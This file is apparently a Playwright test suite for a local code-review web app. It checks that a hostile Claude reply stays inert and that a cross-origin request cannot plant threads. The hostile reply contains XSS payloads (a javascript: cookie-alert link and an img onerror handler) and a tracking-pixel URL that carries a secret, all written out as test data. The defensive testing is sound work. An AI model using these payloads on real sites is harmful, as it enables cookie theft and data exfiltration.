import { expect, test } from "@playwright/test";

const token = "e2e";
const headers = { "x-geam-token": token };
// the second review of the test server (serve.ts): no other test leaves threads in it
const two = `http://127.0.0.1:${Number(new URL(process.env.BASE_URL!).port) + 1}`;
const twoHeaders = { "x-geam-token": "e2e-two" };

test("the page works under its security policy, and a hostile reply from Claude stays inert", async ({ page, request }) => {
  const violations: string[] = [];
  page.on("console", (m) => /Content Security Policy/i.test(m.text()) && violations.push(m.text()));
  await page.addInitScript(() =>
    document.addEventListener("securitypolicyviolation", (e) => ((window as any).__csp ??= []).push(`${e.violatedDirective} ${e.blockedURI}`)),
  );
  let dialogs = 0;
  page.on("dialog", (d) => (dialogs++, d.dismiss()));

  await page.goto(`${two}/?t=e2e-two`);
  await expect(page.locator("#files .file")).toHaveCount(3);
  await page.locator("#files .file", { hasText: "util.py" }).click();
  await expect(page.locator("#filename")).toHaveText("pkg/util.py");
  await expect(page.locator(".editor.modified")).toContainText("def greet(name: str) -> str:"); // Monaco's diff worker ran

  const t = await (
    await request.post(`${two}/api/threads`, { headers: twoHeaders, data: { path: "pkg/util.py", side: "new", line: 1, endLine: 1, text: "is this safe?", send: false } })
  ).json();
  const reply = [
    "[click me](javascript:alert(document.cookie))",
    "<img src=x onerror=alert(1)>",
    "![pixel](http://127.0.0.1:9/leak.png?d=secret)",
    "[docs](https://example.com)",
  ].join("\n\n");
  expect((await request.post(`${two}/internal/reply`, { headers: twoHeaders, data: { id: t.id, text: reply } })).ok()).toBe(true);

  await page.evaluate(() => (window as any).geam.diffEditor().getModifiedEditor().revealLine(1));
  const thread = page.locator(`.geam-thread[data-thread="${t.id}"]`);
  await expect(thread).toContainText("click me");
  await expect(thread).toContainText("<img src=x onerror=alert(1)>"); // shown as text
  await expect(thread.locator("a", { hasText: "docs" })).toHaveAttribute("href", "https://example.com");
  await expect(thread.locator("a", { hasText: "image: pixel" })).toHaveAttribute("rel", "noopener noreferrer");
  await expect(thread.locator('a[href^="javascript"]')).toHaveCount(0);
  await expect(thread.locator("img")).toHaveCount(0);
  await thread.getByText("click me").click();
  await page.waitForTimeout(300);
  expect(dialogs).toBe(0);

  expect(await page.evaluate(() => (window as any).__csp ?? [])).toEqual([]);
  expect(violations).toEqual([]);
  await request.post(`${two}/api/threads/${t.id}/delete`, { headers: twoHeaders });
});

test("another page on localhost cannot use the review's cookie", async ({ page }) => {
  await page.goto(`/?t=${token}`); // the cookie is set
  await expect(page.locator("#files .file")).toHaveCount(3);
  const other = new URL(page.url());
  other.port = String(Number(other.port) + 2); // the test server's control port: another origin on 127.0.0.1
  await page.goto(`${other.origin}/nothing-here`);
  const target = new URL(`/api/threads`, process.env.BASE_URL).toString();
  const status = await page.evaluate(async (target) => {
    const r = await fetch(target, { method: "POST", credentials: "include", mode: "no-cors", body: JSON.stringify({ path: "pkg/main.py", line: 1, text: "planted", send: false }) });
    return r.type;
  }, target);
  expect(status).toBe("opaque");
  // nothing was planted
  const r = await page.request.get(target, { headers });
  expect((await r.json()).threads.some((x: any) => x.messages.some((m: any) => m.text === "planted"))).toBe(false);
});
